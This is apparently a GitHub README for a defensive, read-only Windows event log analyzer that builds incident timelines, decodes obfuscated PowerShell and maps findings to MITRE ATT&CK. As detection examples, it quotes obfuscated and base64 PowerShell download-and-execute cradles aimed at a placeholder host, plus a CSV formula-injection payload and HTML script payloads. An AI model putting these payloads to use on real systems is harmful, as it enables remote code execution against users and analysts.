# EventLog-Analyzer

**A safe, read-only Windows Event Log analyzer and incident timeline builder for blue-team / SOC work.**

EventLog-Analyzer reads *exported* Windows Event Logs, applies rule-based
detections and correlations, reconstructs an incident timeline, maps findings to
MITRE ATT&CK, and produces JSON / CSV / HTML reports with plain-language analyst
guidance.

It answers one question for a junior SOC analyst: **"What happened on this
Windows machine, and in what order?"**

> Read-only investigation assistant. It does **no** live monitoring, blocking, or
> system modification, and it is **not** a SIEM, EDR, or antivirus. It reads the
> file you give it and nothing else.

Companion project to [IOC-Scanner](https://github.com/AbdelrahmanELSAYEDDD/ioc-scanner):
that one does IOC/file/network scanning; this one does **host-based investigation
and incident timeline reconstruction**.

---

## What testing against a real Windows log taught me

I built v1 against handcrafted fixtures. All 67 tests passed. Then I exported an
actual Security log with `wevtutil` — and the tool failed in two ways, the second
of which is the more important lesson.

**1. It crashed.**
```
error: Could not parse XML: not well-formed (invalid token): line 1, column 11
```
PowerShell's `>` redirection writes **UTF-16LE with a BOM**. My parser read UTF-8,
so the BOM became replacement characters and every other byte became a `NUL` —
which lands exactly at column 11.

**2. Worse: it silently lied.**
Once I re-exported as UTF-8, it parsed 200 events and confidently reported
**"no suspicious findings."** That was wrong. Windows records timestamps with
**100-nanosecond precision — 7 fractional digits** (`…49.5031704Z`). Python's
`%f` accepts at most 6, and `fromisoformat` on Python ≤3.10 accepts only 3 or 6.
So every real timestamp parsed as `None`. Every correlation rule begins by
filtering to events *with* timestamps — so **all five correlation rules silently
did nothing**, the incident story died, and the tool reported a clean bill of
health for a log it had not actually analyzed.

A crash is a good bug: it's loud. **A detection tool that silently reports
"clean" is the worst possible bug**, and my green test suite never caught it
because it only ever tested my own fixtures.

**What v2 does about it:** encoding sniffing (UTF-16/BOM/UTF-8), sub-microsecond
timestamp handling, a committed real-shaped `wevtutil` fixture in the test suite,
and — most importantly — the tool now **refuses to fail quietly**: if events lack
usable timestamps it prints a loud warning, records `correlations_ran: false` in
the report metadata, and says explicitly that the result *is not evidence that
nothing happened*.

**Verified on a real export.** The exact command that used to crash
(`wevtutil qe Security /f:xml /c:200 /rd:true > real_security.xml`, i.e. UTF-16)
now parses 200 events with fully resolved 100-nanosecond timestamps
(`2026-07-13T03:34:17.449743`), `events_without_timestamp: 0`, and
`correlations_ran: true`. Larger exports were timed at 1,000 events (2.4 MB) in
~0.29 s and 5,000 events (12 MB) in ~0.67 s.


### What a hostile review taught me (v3)

v2 fixed the crashes but a detailed review found the tool still cried wolf. The
worst example: **a user mistyping their password at their own keyboard and then
logging in was reported HIGH severity**, exit code 2 — the single most common
benign sequence in Windows. The cause was subtle: I had "scoped" the rule to
*same IP or same host*, but on a single-host export the host check is always
true, so the scoping did nothing. And `logon_type` — the field that separates a
console typo from a remote attack — was parsed and then never used.

v3 is about **detection quality**, not crashes:

- Authentication correlations now use **logon type**: only *remote* auth (3/8/10)
  can raise a high-confidence "credentials guessed" finding; console typos (2/11)
  are low-severity context.
- **Machine and service accounts** (`HOST$`, `SYSTEM`, `LOCAL SERVICE`) and
  placeholder IPs (`-`, `::1`) are downgraded, not alerted on — they are the
  bulk of real-world noise. Downgraded, not discarded, so nothing is hidden.
- Real `4732` events carry `MemberName='-'` with the identity in **`MemberSid`**;
  the create-then-elevate chain now matches on **SID**, which it silently missed
  before.
- The password-spray rule was **O(n²)** (minutes on a busy DC); it is now linear.
- **Risk score and exit code are computed before `--min-severity`** — a display
  filter no longer changes the incident verdict.
- Reports now record full **provenance** (input + config SHA-256, effective
  thresholds, `analysis_status`) without leaking allow-list contents.
- Duplicate source records are **deduplicated** so overlapping exports can't
  inflate findings.
- A **benign-scenario test suite** now asserts the tool stays quiet on the normal
  activity that resembles each attack — because a detection is only finished when
  it also does not fire on the lookalike.

### Beating keyword evasion (v4)

The honest weakness of v3 was that its rules were substring matches, and
substring matches are trivially evaded. These are the same command; v3 caught
only the first:

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://x')      # caught
I`E`X (New-Object Net.We`bClient).Download`String('http://x')  # missed
('I'+'E'+'X')(New-Object Net.WebClient)                        # missed
powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...    # missed
```

v4 adds `deobfuscate.py`, which does two things:

**It decodes.** Commands are peeled into layers — base64 (repeatedly, since
payloads nest), backticks, concatenation, `[char]` codes, format operators,
reversal — and rules match against *every* layer. The report prints the decoded
command, which is usually the most useful line in it.

**It treats hiding as evidence.** Decoding alone is an arms race a static tool
can't win; an attacker can always invent a new encoding. But they still have to
*hide*, and hiding is measurable: shattered keywords, long base64 blobs,
character-code arithmetic, chained `-replace`. `EVTX-OBFUS` fires on that
evidence **even when no known-bad keyword is present**, mapped to
**T1027.010 Command Obfuscation** — so a payload the keyword list has never seen
is still caught. It degrades to "this is hidden" instead of failing silently.

Severity follows the weight of evidence, not the mere presence of a keyword: a
lone `Invoke-WebRequest` to an internal server is medium context; a base64 blob
that decodes to a download cradle is critical. The benign half of
`tests/test_deobfuscation.py` proves ordinary admin scripts stay quiet.

Try it: `python eventlog_analyzer.py -i sample_logs/obfuscated_sample.json --summary --timeline`
(5 obfuscated commands detected, 2 legitimate scripts ignored).

---

## Features

- **Multi-format parsing** — Windows XML (including bare `wevtutil` fragments and
  UTF-16), CSV, JSON, and `.evtx` (optional `python-evtx`).
- **Detections** — 9 single-event rules + **6 correlation rules**, including
  **password spraying** and **obfuscated commands**.
- **Obfuscation-resistant** — decodes base64 (including nested), backticks,
  string concatenation, `[char]` codes, format operators and reversal, then
  matches against every decoded layer. Flags *deliberate concealment itself*,
  so novel payloads with no known keyword are still caught.
- **Deduplication** — one real behaviour produces one finding, not four.
- **Aggregation** — logons are timeline *context*, not one alert each.
- **Incident timeline** + a cautious plain-language **incident story**.
- **Honest MITRE mapping** — every finding states whether the event was merely
  *observed*, is *consistent with* a technique, or the technique is *likely*.
- **Severity + confidence, each with a stated reason**, and a 0–100 risk score.
- **Analyst guidance** per finding: benign causes, first step, investigation steps.
- **Kerberos & authentication pack** — 4771 pre-auth failures (with failure-code
  meaning), 4740 lockouts, 4648 explicit credentials, and cautious 4769
  service-ticket enumeration. Clock skew, machine accounts, and stale saved
  passwords are treated as the benign causes they usually are.
- **Interactive HTML report** — search plus filters for severity, confidence,
  host, user, IP, event ID, rule, MITRE technique, and active/suppressed; sorting
  and a live result count. One self-contained file, no external resources.
- **`--redact` portfolio mode** — deterministic pseudonyms (`USER-001`,
  `HOST-001`, `IP-PUBLIC-001`) so reports can be published safely. Analysis,
  severity, risk score, and exit code are unchanged.
- **Tunable** — thresholds, keywords, privileged groups, and allow-lists via `--config`.
- **Tuning is disclosed, never silent** — an allow-list changes results, so the tool
  re-analyses with allow-lists cleared and reports exactly which findings were
  hidden (retained in full), plus warnings when a config weakens detection.
- **Safe output** — HTML escaping and CSV formula-injection defence (see Security).
- **Provenance & tuning disclosure** — input SHA-256, tool + ruleset version, scan time, and the effective config in every report. If an allow-list hid a finding, the report says so and keeps the finding.
- **488 tests** (incl. benign-scenario and obfuscation suites) at **94% coverage**, plus **ruff** linting and **mypy** type-checking, all green in CI on **Windows and Linux**, Python **3.9–3.12**.

---

## Install

Requires **Python 3.9+**. The core tool uses only the standard library.

```bash
git clone https://github.com/AbdelrahmanELSAYEDDD/EventLog-Analyzer.git
cd EventLog-Analyzer

python -m venv .venv
source .venv/bin/activate         # Windows: .\.venv\Scripts\Activate.ps1

pip install -r requirements-dev.txt   # pytest, for running the tests
pip install python-evtx               # optional: read .evtx directly
```

---

## Usage

```bash
# Full analysis of the bundled incident sample
python eventlog_analyzer.py --input sample_logs/suspicious_sample.json --format all --summary --timeline

# A real Windows export (see "Exporting a real log" below)
python eventlog_analyzer.py --input security.xml --format html --summary

# Hide low-severity context, show only real findings
python eventlog_analyzer.py --input security.xml --min-severity medium

# Tune thresholds / allow-list a noisy service account
python eventlog_analyzer.py --input security.xml --config config.example.json
```

| Option | Description |
|---|---|
| `--input`, `-i` | Exported log (`.xml`, `.csv`, `.json`, `.evtx`) |
| `--output`, `-o` | Report directory (default: `reports`) |
| `--format`, `-f` | `json` \| `csv` \| `html` \| `all` |
| `--min-severity` | `low` \| `medium` \| `high` \| `critical` |
| `--config`, `-c` | JSON file overriding thresholds / keywords / allow-lists |
| `--timeline` / `--summary` | Print the timeline / incident story |
| `--quiet` / `--debug` | Silence output / verbose logging + full tracebacks |
| `--version` | Print version |

**Exit codes:** `0` clean · `1` error · `2` suspicious (medium+) findings.
Low-severity context findings alone still exit `0`.

### Exporting a real log

```powershell
# Works: explicit UTF-8
wevtutil qe Security /f:xml /c:200 /rd:true | Out-File -Encoding utf8 security.xml

# Also works now: PowerShell's default redirection (UTF-16) is auto-detected
wevtutil qe Security /f:xml /c:200 /rd:true > security.xml
```
Run the terminal **as Administrator** or the Security log returns "Access is denied".

---

## Example output

```
  Parsed 19 event(s); produced 11 finding(s).
  (3 duplicate finding(s) suppressed by correlations.)
  Severity: critical=1 high=6 medium=2 low=2   Risk score: 100/100

  Incident story
  ------------------------------------------------------------------
  Between 2024-01-15 02:14:01 and 2024-01-15 02:22:00 on host 'WIN-HOST01',
  repeated failed logons were observed from a single source; a successful logon
  followed those failures from the same origin, suggesting the credentials may
  have been guessed; a new user account was created; an account was added to a
  privileged group; a new service was installed (a persistence mechanism); a
  scheduled task was created; suspicious PowerShell was executed; the security
  event log was cleared. Taken together, this sequence is consistent with a
  multi-stage intrusion (credential access -> account access -> persistence ->
  execution -> defense evasion) and warrants prompt investigation. Events that
  follow one another in time are not proof of causation.

  Timeline
  ------------------------------------------------------------------
  [HIGH    ] 02:14:01  Possible brute-force / password guessing   (T1110)
  [LOW     ] 02:14:01  11 failed logons for 'admin'
  [HIGH    ] 02:16:30  Failed logons followed by a successful logon (T1110)
  [MEDIUM  ] 02:17:10  New user account created                    (T1136)
  [HIGH    ] 02:17:45  New account added to a privileged group     (T1098)
  [HIGH    ] 02:18:20  Logon followed by service installation      (T1543.003)
  [HIGH    ] 02:19:05  Suspicious PowerShell script block          (T1059.001)
  [HIGH    ] 02:19:40  Suspicious process creation                 (T1059)
  [MEDIUM  ] 02:20:15  Scheduled task created                      (T1053.005)
  [CRITICAL] 02:22:00  Suspicious PowerShell followed by log clearing (T1070.001)
```

A rendered report is committed at [`reports/sample_report.html`](reports/sample_report.html).

---

## Detections

| Category | Event ID(s) | Severity | MITRE |
|---|---|---|---|
| Logon activity (aggregated context) | 4624 / 4625 | low | *none — a logon is not technique abuse* |
| Brute force | 4625 ×N from one source | medium/high | T1110 |
| **Password spraying** | 4625 vs many accounts | high | T1110.003 |
| Remote failed logons → success (same routable IP, windowed) | 4625 → 4624 | high | T1078 |
| New account created | 4720 | medium | T1136 |
| Account enabled | 4722 | medium | T1098 |
| Added to group | 4728/4732/4756 | high *if privileged* | T1098 |
| New service installed | 7045/4697 | high *if suspicious path* | T1543.003 |
| Scheduled task created (**action inspected**) | 4698 | high / medium | T1053.005 |
| Security log cleared | 1102 | high | T1070.001 |
| Suspicious PowerShell | 4104 | high | T1059.001 |
| Suspicious process / LOLBin | 4688 | high | T1059 / T1218 |
| **Obfuscated command line** | 4104 / 4688 | high / medium | **T1027.010** |

Plus correlations: logon → service install, account → privileged group, and
suspicious PowerShell → log clear (critical).
Full reference, thresholds, and known gaps: **[`docs/detections.md`](docs/detections.md)**.

### MITRE mappings are indicative, not proof

Each finding carries a `mitre_mapping_basis`:

| Basis | Meaning |
|---|---|
| `event_observed` | The event happened. **No abuse implied.** |
| `technique_possible` | Consistent with the technique; needs validation. |
| `technique_likely` | Multiple signals align. Likely, still not proven. |

v1 mapped every successful logon to T1078 and every single failed logon to T1110.
That was wrong, and v2 does not do it.

---

## Reports

- **`report.json`** — metadata (input SHA-256, tool + ruleset version,
  `events_without_timestamp`, `correlations_ran`, risk score), findings,
  `suppressed_detections`, timeline, story, limitations.
- **`report.csv`** — one row per finding, formula-injection-safe.
- **`report.html`** — self-contained: risk score, severity cards, incident story,
  timeline, findings table with expandable guidance, limitations.

---

## Security

Log content is **attacker-controlled** — a username can contain `<script>`.

- **HTML escaping** — every user-controlled field (host, user, IP, command line,
  evidence, title, story) is escaped. Tested with `<script>` and
  `<img onerror>` payloads in each field.
- **CSV formula-injection defence (CWE-1236)** — a cell beginning `=`, `+`, `-`,
  `@`, tab, or CR is prefixed with `'`. Without this, a username of
  `=cmd|'/C calc'!A1` executes when an analyst opens the CSV in Excel.

### Privacy

- **Never commit real logs or real reports.** `.gitignore` excludes `reports_*/`,
  `real_*.xml`, and `*.evtx` by default; only the sanitized
  `reports/sample_report.html` is committed on purpose.
- Reports contain usernames, hostnames, SIDs, and IPs. **Review before sharing,
  and redact screenshots.**

---

## Testing

```bash
pip install -r requirements-dev.txt   # or: pip install -e ".[dev]"

python -m pytest -q                       # 488 tests
python -m pytest -q --cov=. --cov-report=term-missing   # with coverage (94%)
python -m ruff check .                    # lint  -> "All checks passed!"
python -m mypy .                          # type check -> "Success: no issues found"
python -m pip_audit                       # dependency audit (dev-only tool)
```

Focused runs use **markers**, not name matching. Test names describe what they
assert ("payloads_cannot_escape"), not the attack class, so
`-k "html and injection"` matches nothing:

```bash
python -m pytest -m security       # HTML escaping, CSV injection, redaction leaks, hygiene
python -m pytest -m injection      # HTML/CSV payload tests specifically
python -m pytest -m benign         # false-positive guards: the tool must stay QUIET
python -m pytest -m regression     # guards for defects that actually occurred
python -m pytest -m performance    # complexity/scaling guards
python -m pytest tests/test_authentication.py -v    # Kerberos / lockout / explicit creds
```

Coverage is a **developer artefact**: `--cov-report=html` writes `htmlcov/`,
which is git-ignored because a coverage page embeds absolute local paths.
Coverage measures which lines executed, not whether behaviour is correct.

All four are wired into CI and run on every push across Windows and Linux,
Python 3.9-3.12.

Coverage includes: **real-shaped UTF-16 `wevtutil` fragments**, UTF-8/UTF-16 BOMs,
**7-digit Windows timestamps**, duplicate `<Data Name>` elements, missing
`System`/`EventData` nodes, `UserData` sections, malformed and empty input, every
detection rule, the **false positives v1 produced**, suppression/dedup, HTML
escaping of every field, CSV formula injection, config validation, CLI exit codes,
and the **loud warning when timestamps are unparseable**.

CI runs on **Windows and Linux**, Python **3.9–3.12** — the multi-version matrix
exists because a Python 3.10 f-string incompatibility once broke the tool on the
very version I develop on.

---

## Project structure

```
EventLog-Analyzer/
├── eventlog_analyzer.py     # CLI (parse -> detect -> timeline -> report)
├── config.py                # tunable thresholds, keywords, allow-lists
├── models.py                # NormalizedEvent, Detection, AnalysisResult
├── parsers.py               # XML / CSV / JSON / EVTX + encoding & timestamp handling
├── detections.py            # single-event, aggregate, and correlation rules
├── timeline.py              # timeline + plain-language incident story
├── guidance.py              # analyst guidance per detection category
├── reports.py               # JSON / CSV / HTML writers (escaping + CSV safety)
├── sample_logs/             # sanitized samples incl. real-shaped UTF-16 fixture
├── tests/                   # 488 pytest tests
├── docs/detections.md       # full rule + MITRE reference
├── .github/workflows/ci.yml # Windows + Linux, Python 3.9-3.12
├── config.example.json
└── README.md
```

---


## Screenshots

**Incident report** (synthetic sample, safe to publish) —
open [`reports/sample_report_redacted.html`](reports/sample_report_redacted.html) in a browser.

![Fresh install and full test suite](screenshots/tests-passing.png)

*Installed from a clean virtual environment, then the full suite run: 488 tests
passing. Local paths are masked.*

![Test coverage by module](screenshots/coverage-by-module.png)

![Test coverage by function](screenshots/coverage-by-function.png)

*Coverage measures which lines the tests executed — not whether the behaviour is
correct. It is included as engineering evidence, not as a correctness claim.*

## Limitations

- Exported logs only. Read-only: no live monitoring, collection, blocking, or response.
- **Rule-based and not exhaustive.** It covers a limited set of event IDs and
  **cannot prove the absence of an intrusion.**
- Rules now **decode and see through common obfuscation** (base64, backticks, concatenation, `[char]`, format operators) and flag concealment itself. **Runtime-only** constructs still evade static analysis: payloads fetched from the network at execution time, or built from external input.
- Correlation is **time-based**: events that follow one another are not proof of causation.
- Correlations need parseable timestamps; undated events are excluded and reported.
- Findings **require analyst validation** against other telemetry (EDR, SIEM, network).
- **Performance (measured on real `wevtutil` Security exports, Windows laptop, Python 3.10):**
  1,000 events / 2.4 MB in ~0.29 s · 5,000 events / 12 MB in ~0.67 s ·
  32,000 events via `.evtx` parsed successfully. XML is parsed into memory in
  full, so the practical ceiling is roughly **50–100 MB** before memory pressure;
  streaming (`iterparse`) is on the roadmap.
- Not a SIEM, EDR, or antivirus.

## Future improvements

Sigma-rule import · Kerberos (4768/4769/4771) and RDP/WMI detections · Sysmon
support · streaming `iterparse` for very large logs · parsing scheduled-task
*actions* · multi-host dashboard.

---

## For interviews

> "It's a read-only DFIR helper: give it an exported Windows event log and it
> reconstructs the incident — normalizing XML/CSV/JSON/EVTX, running single-event
> and correlation rules, and producing a timeline plus a plain-language story with
> MITRE mappings and analyst guidance.
>
> The most useful thing I learned came from testing it on a **real** Security log.
> It crashed, because PowerShell writes UTF-16 and I'd assumed UTF-8. I fixed that,
> and then it did something far worse: it parsed 200 events and reported *'no
> suspicious findings'* — because Windows uses 7-digit fractional-second timestamps
> that Python ≤3.10 rejects, so every timestamp became null, and my correlation
> rules all silently no-oped. My 67 green tests never caught it because they only
> tested my own fixtures.
>
> So v2 fails **loudly**: if timestamps don't parse, it says so and records
> `correlations_ran: false`. I also cut findings from 25 to 11 on the same sample by
> deduplicating and aggregating, fixed a false positive where a mistyped password
> followed by a normal logon eight hours later was flagged high, added password-spray
> detection, and stopped mapping every ordinary logon to MITRE T1078."

## License

MIT — see [LICENSE](LICENSE).
